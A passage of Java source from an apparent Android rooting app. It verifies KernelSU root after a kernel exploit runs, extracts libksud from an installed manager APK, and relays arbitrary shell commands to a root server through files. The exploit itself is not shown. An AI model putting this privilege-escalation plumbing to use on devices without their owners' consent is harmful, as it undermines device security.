                        + "echo '###ksud'; ls -l /data/adb/ksud 2>&1; "
                        + "echo '###suid'; " + suId + "; "
                        + "echo '###suenf'; " + suEnf,
                60000, null);
        append("---- KernelSU proof ----");
        for (String line : r.stdout.split("\n")) {
            if (!line.trim().isEmpty()) append("  " + line);
        }
        if (!r.stderr.trim().isEmpty()) append("  stderr: " + r.stderr.trim());
        if (r.channelDead || r.timedOut || r.code != 0) {
            append("[X] KernelSU proof command failed: channelDead=" + r.channelDead
                    + " timedOut=" + r.timedOut + " code=" + r.code
                    + " error=" + r.error + " stderr=" + r.stderr.trim());
            return false;
        }
        boolean root = false;
        for (String line : section(r.stdout, "suid").split("\n")) {
            if (line.trim().equals("0")) { root = true; break; }
        }
        boolean enforcing = false;
        for (String line : section(r.stdout, "suenf").split("\n")) {
            if (line.trim().equals("Enforcing")) { enforcing = true; break; }
        }
        boolean module = section(r.stdout, "mod").toLowerCase(Locale.US).contains("kernelsu");
        append("[*] su_uid0=" + root + " su_enforce=" + enforcing
                + " module_loaded=" + module);
        return root && enforcing && module;
    }

    private MgrInfo selectedManagerInfo() {
        if (selectedManager == null) return null;
        for (MgrInfo m : readManagersFromManifest()) if (selectedManager.equals(m.name)) return m;
        return null;
    }

    private static String normalizeVersion(String v) {
        if (v == null) return "";
        String t = v.trim();
        if (t.startsWith("v") || t.startsWith("V")) t = t.substring(1);
        return t;
    }

    private void extractLibksud(String pkg) throws Exception {
        android.content.pm.PackageInfo pi = context.getPackageManager().getPackageInfo(pkg, 0);
        String apk = pi.applicationInfo != null ? pi.applicationInfo.sourceDir : null;
        if (apk == null) throw new java.io.IOException("no sourceDir for " + pkg);
        String installedVer = pi.versionName == null ? "" : pi.versionName.trim();
        MgrInfo mi = selectedManagerInfo();
        String expectedVer = (mi != null && mi.version != null) ? mi.version.trim() : "";
        if (!expectedVer.isEmpty() && !installedVer.isEmpty()
                && !normalizeVersion(expectedVer).equals(normalizeVersion(installedVer))) {
            append("[!] manager version mismatch: manifest=" + expectedVer
                    + " installed=" + installedVer + " (" + pkg + ")");
            throw new java.io.IOException("manager " + pkg + " version " + installedVer
                    + " does not match bundled kernelsu.ko version " + expectedVer
                    + "; install the matching manager or rebuild assets");
        }
        byte[] lib = null;
        String entryName = null;
        String[] candidates = {"lib/arm64-v8a/libksud.so", "lib/arm64/libksud.so"};
        try (java.util.zip.ZipFile zf = new java.util.zip.ZipFile(apk)) {
            for (String cand : candidates) {
                java.util.zip.ZipEntry e = zf.getEntry(cand);
                if (e == null || e.isDirectory()) continue;
                try (java.io.InputStream in = zf.getInputStream(e)) {
                    ByteArrayOutputStream bos = new ByteArrayOutputStream();
                    byte[] buf = new byte[65536];
                    int n;
                    while ((n = in.read(buf)) != -1) bos.write(buf, 0, n);
                    byte[] data = bos.toByteArray();
                    if (data.length == 0) continue;
                    lib = data;
                    entryName = cand;
                    break;
                }
            }
        }
        if (lib == null) {
            throw new java.io.IOException("libksud.so not found in " + apk + " (" + pkg + ")");
        }
        append("[*] extractLibksud: " + pkg + " ver=" + installedVer
                + " entry=" + entryName + " size=" + lib.length);
        ShizukuShell.pushBytes(lib, LIBKSUD_DEV, 0644, this::append);
    }

    private String manifestPackageName() {
        if (selectedManager != null) {
            java.util.List<MgrInfo> mgrs = readManagersFromManifest();
            for (MgrInfo m : mgrs) {
                if (selectedManager.equals(m.name)) return m.packageName;
            }
        }
        return null;
    }

    private String managerPackage() {
        String pkg = manifestPackageName();
        if (pkg != null && validPkgName(pkg)) return pkg;
        String[] fallback = {
            "com.rifsxd.ksunext", "me.weishu.kernelsu",
            "com.derq31.kernelsu", "com.king.kernelsu",
            "com.resukisu.resukisu", "me.yuki.fina", "com.sukisu.nova"
        };
        for (String p : fallback) {
            try {
                context.getPackageManager().getPackageInfo(p, 0);
                return p;
            } catch (Throwable ignored) {}
        }
        return fallback[0];
    }

    private boolean managerInstalled() {
        try {
            context.getPackageManager().getPackageInfo(managerPackage(), 0);
            return true;
        } catch (Throwable t) {
            return false;
        }
    }

    // ---------------------------------------------------- multi-manager support

    private static class MgrInfo {
        String name;
        String displayName;
        String packageName;
        String version;
    }

    private String managerDirName() {
        return (selectedManager != null && !selectedManager.isEmpty())
                ? selectedManager : "KernelSU";
    }

    private String readManifestText() throws Exception {
        try (java.io.InputStream is = context.getAssets().open("manifest.json")) {
            java.io.ByteArrayOutputStream bos = new java.io.ByteArrayOutputStream();
            byte[] buf = new byte[2048];
            int n;
            while ((n = is.read(buf)) > 0) bos.write(buf, 0, n);
            return bos.toString("UTF-8");
        }
    }

    private String readManifestDefault() {
        try {
            JSONObject root = new JSONObject(readManifestText());
            if (!root.has("default") || root.isNull("default")) return null;
            String d = String.valueOf(root.opt("default")).trim();
            return d.isEmpty() ? null : d;
        } catch (Throwable t) {
            return null;
        }
    }

    private static String optString(JSONObject obj, String key) {
        if (obj == null || !obj.has(key) || obj.isNull(key)) return null;
        Object v = obj.opt(key);
        return v == null ? null : String.valueOf(v);
    }

    private java.util.List<MgrInfo> readManagersFromManifest() {
        java.util.List<MgrInfo> out = new java.util.ArrayList<>();
        try {
            JSONObject root = new JSONObject(readManifestText());
            JSONArray arr = root.optJSONArray("managers");
            if (arr == null) return out;
            for (int i = 0; i < arr.length(); i++) {
                JSONObject obj = arr.optJSONObject(i);
                if (obj == null) continue;
                MgrInfo m = new MgrInfo();
                m.name = optString(obj, "name");
                m.displayName = optString(obj, "display_name");
                m.packageName = optString(obj, "package_name");
                m.version = optString(obj, "version");
                if (m.name != null && m.packageName != null) {
                    if (m.displayName == null || m.displayName.isEmpty())
                        m.displayName = m.name;
                    out.add(m);
                }
            }
        } catch (Throwable t) {
            append("[!] readManagersFromManifest: " + t);
        }
        return out;
    }

    private boolean isPkgInstalled(String pkg) {
        try {
            context.getPackageManager().getPackageInfo(pkg, 0);
            return true;
        } catch (Throwable t) {
            return false;
        }
    }

    public List<ManagerOption> refreshManagers() {
        final List<MgrInfo> managers = readManagersFromManifest();
        if (managers.isEmpty()) {
            append("[!] no managers found in manifest.json");
            managerOptions = new ArrayList<>();
            notifyManagers(managerOptions, 0);
            return managerOptions;
        }
        List<ManagerOption> options = new ArrayList<>();
        for (int i = 0; i < managers.size(); i++) {
            MgrInfo m = managers.get(i);
            boolean installed = isPkgInstalled(m.packageName);
            options.add(new ManagerOption(m.name, m.displayName, m.packageName,
                    m.version, installed));
        }

        String saved = context.getSharedPreferences(PREFS, Context.MODE_PRIVATE)
                .getString("manager", null);
        int pick = -1;
        if (saved != null) {
            for (int i = 0; i < managers.size(); i++) {
                if (managers.get(i).name.equals(saved)) { pick = i; break; }
            }
        }
        if (pick < 0) {
            String def = readManifestDefault();
            if (def != null) {
                for (int i = 0; i < managers.size(); i++) {
                    MgrInfo m = managers.get(i);
                    if (def.equals(m.name) || def.equals(m.packageName)) {
                        pick = i;
                        break;
                    }
                }
            }
        }
        if (pick < 0) {
            for (int i = 0; i < managers.size(); i++) {
                if (isPkgInstalled(managers.get(i).packageName)) { pick = i; break; }
            }
        }
        if (pick < 0) pick = 0;

        managerOptions = options;
        selectedManager = managers.get(pick).name;
        append("[*] Manager selected: " + selectedManager
                + " pkg=" + managers.get(pick).packageName
                + (isPkgInstalled(managers.get(pick).packageName)
                        ? " [installed]" : " [NOT installed]"));
        notifyManagers(options, pick);
        return options;
    }

    private void notifyManagers(final List<ManagerOption> options, final int selectedIndex) {
        runOnMain(new Runnable() {
            @Override
            public void run() {
                if (listener != null) listener.onManagersChanged(options, selectedIndex);
            }
        });
    }

    public void selectManager(int index) {
        if (index < 0 || index >= managerOptions.size()) return;
        ManagerOption m = managerOptions.get(index);
        if (m.name.equals(selectedManager)) return;
        selectedManager = m.name;
        context.getSharedPreferences(PREFS, Context.MODE_PRIVATE)
                .edit().putString("manager", selectedManager).apply();
        append("[*] Manager changed: " + selectedManager + " pkg=" + m.packageName);
    }

    // -------------------------------------------------------------- rootcmd

    public void submitRootCommand(String raw) {
        final String cmd = raw == null ? "" : raw.trim();
        if (cmd.isEmpty()) return;
        final int len = cmd.getBytes(StandardCharsets.UTF_8).length;
        if (len > 500) {
            append("[X] rootcmd rejected: command is " + len
                    + " bytes (max 500).");
            toast("Command too long (max 500 bytes)");
            return;
        }
        runInBackground("rootcmd", new Runnable() {
            @Override
            public void run() {
                runRootCommand(cmd);
            }
        });
    }

    private String runRootCommand(String command) {
        append("[*] rootcmd: " + command);
        try {
            int len = command.getBytes(StandardCharsets.UTF_8).length;
            if (len > 500) {
                append("[X] rootcmd rejected: command is " + len
                        + " bytes (max 500).");
                return "";
            }
            ShizukuShell.Result c = ShizukuShell.sh(
                    ": > " + RS_OUT + "; : > " + RS_STATUS, 10000, null);
            if (c.channelDead || c.timedOut || c.code != 0) {
                append("[X] could not clear rootcmd files: channelDead="
                        + c.channelDead + " timedOut=" + c.timedOut
                        + " code=" + c.code + " error=" + c.error
                        + " stderr=" + c.stderr.trim());
                return "";
            }

            byte[] payload = (command + "\n").getBytes(StandardCharsets.UTF_8);
            ShizukuShell.Result w = ShizukuShell.exec(
                    new String[]{"/system/bin/sh", "-c", "cat > " + RS_CMD},
                    null, payload, 15000, null);
            if (w.channelDead || w.timedOut || w.code != 0) {
                append("[X] could not write root command: code=" + w.code
                        + " timedOut=" + w.timedOut + " channelDead=" + w.channelDead
                        + " error=" + w.error + " stderr=" + w.stderr.trim());
                return "";
            }

            ShizukuShell.Result r = ShizukuShell.sh(
                    "i=0; while [ ! -s " + RS_STATUS + " ] && [ $i -lt 200 ]; do "
                            + "sleep 0.1; i=$((i+1)); done; "
                            + "echo '###out'; cat " + RS_OUT + " 2>/dev/null; "
                            + "echo '###status'; cat " + RS_STATUS + " 2>/dev/null",
                    30000, null);
            if (r.channelDead || r.timedOut || r.code != 0) {
                append("[X] rootcmd wait failed: channelDead=" + r.channelDead
                        + " timedOut=" + r.timedOut + " code=" + r.code
                        + " error=" + r.error + " stderr=" + r.stderr.trim());
                return "";
            }
            String status = section(r.stdout, "status");
            String out = section(r.stdout, "out");
            for (String line : r.stdout.split("\n")) {
                if (!line.trim().isEmpty()) append("  " + line);
            }
            if (status.isEmpty()) {
                append("[!] rootserver did not answer (not running, or command failed).");
            }
            return out;
        } catch (Throwable t) {
            append("[X] rootcmd failed: " + t);
            return "";
        }
    }

    private void sendQuit() {
        append("[*] sending quit to rootserver");
        try {
            ShizukuShell.Result c = ShizukuShell.sh(": > " + RS_STATUS, 10000, null);
            if (c.channelDead || c.timedOut || c.code != 0) {
                append("[X] could not clear rootserver status: channelDead="
                        + c.channelDead + " timedOut=" + c.timedOut
                        + " code=" + c.code + " error=" + c.error
                        + " stderr=" + c.stderr.trim());
            }
            ShizukuShell.Result w = ShizukuShell.exec(
                    new String[]{"/system/bin/sh", "-c", "cat > " + RS_CMD},
                    null, "quit\n".getBytes(StandardCharsets.UTF_8), 15000, null);
            if (w.channelDead || w.timedOut || w.code != 0) {
                append("[X] quit write failed: code=" + w.code
                        + " timedOut=" + w.timedOut + " channelDead=" + w.channelDead
                        + " error=" + w.error + " stderr=" + w.stderr.trim());
            } else {
                append("[*] quit sent; the rootserver exits without a status file.");
            }
        } catch (Throwable t) {
            append("[X] quit failed: " + t);
        }
    }

    // -------------------------------------------------------------- markers

    private File markerFile() {
        return new File(context.getFilesDir(), "last_run.txt");
    }

    private void writeMarker(String text) {
        try {
            FileOutputStream out = new FileOutputStream(markerFile());
            try {
                out.write(text.getBytes(StandardCharsets.UTF_8));
            } finally {
                out.close();
            }
        } catch (Throwable t) {
            append("[!] could not write last_run marker: " + t);
        }
    }

    private void checkPreviousRun() {
        File f = markerFile();
        if (!f.isFile()) return;
        String text = "";
        try {
            FileInputStream in = new FileInputStream(f);
            try {
                ByteArrayOutputStream out = new ByteArrayOutputStream();
                byte[] buf = new byte[1024];
                int n;
                while ((n = in.read(buf)) != -1) out.write(buf, 0, n);
                text = new String(out.toByteArray(), StandardCharsets.UTF_8).trim();
            } finally {
                in.close();
            }
        } catch (Throwable ignored) {
        }
        if (text.startsWith("STARTED")) {
            append("[!] The previous run did not finish (" + text + ").");
            append("[!] The device may have panicked/rebooted, or the app was killed.");
            append("[!] Treat that attempt as FAILED. Reboot and wait for a settled"
                    + " boot before trying again.");
            appendLastOutput();
            writeMarker("ACKNOWLEDGED " + now());
        } else if (text.startsWith("DONE success")) {
            append("[*] last completed run: " + text);
        } else if (text.startsWith("DONE")) {
            append("[!] The previous run ended without success: " + text);
            append("[!] Do not retry on that boot; reboot and wait for a settled"
                    + " boot (SELinux Enforcing, uptime >= 60 s).");
            appendLastOutput();
            writeMarker("ACKNOWLEDGED " + now());
        }
    }

    /** Last exploit stdout captured before the Shizuku channel died. */
    private File lastOutputFile() {
        return new File(context.getFilesDir(), "exp_last.log");
    }

    private void saveLastOutput(String text) {
        if (text == null || text.isEmpty()) return;
        try {
            FileOutputStream out = new FileOutputStream(lastOutputFile());
            try {
                byte[] b = text.getBytes(StandardCharsets.UTF_8);
                int start = Math.max(0, b.length - 200_000);
                out.write(b, start, b.length - start);
            } finally {
                out.close();
            }
        } catch (Throwable ignored) {
        }
    }

    private String readLastOutput() {
        File f = lastOutputFile();
        if (!f.isFile()) return "";
        try {
            FileInputStream in = new FileInputStream(f);
            try {
                ByteArrayOutputStream out = new ByteArrayOutputStream();
                byte[] buf = new byte[8192];
                int n;
                while ((n = in.read(buf)) != -1) out.write(buf, 0, n);
                return new String(out.toByteArray(), StandardCharsets.UTF_8);
            } finally {
                in.close();
            }
        } catch (Throwable t) {
            return "";
        }
    }

    private void appendLastOutput() {
        String last = readLastOutput();
        if (last.isEmpty()) return;
        String[] lines = last.split("\n");
        int from = Math.max(0, lines.length - 40);
        append("---- last captured exploit output (tail) ----");
        for (int i = from; i < lines.length; i++) {
            if (!lines[i].trim().isEmpty()) append("  " + lines[i]);
        }
    }

    private static String now() {
        return new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US).format(new Date());
    }
}
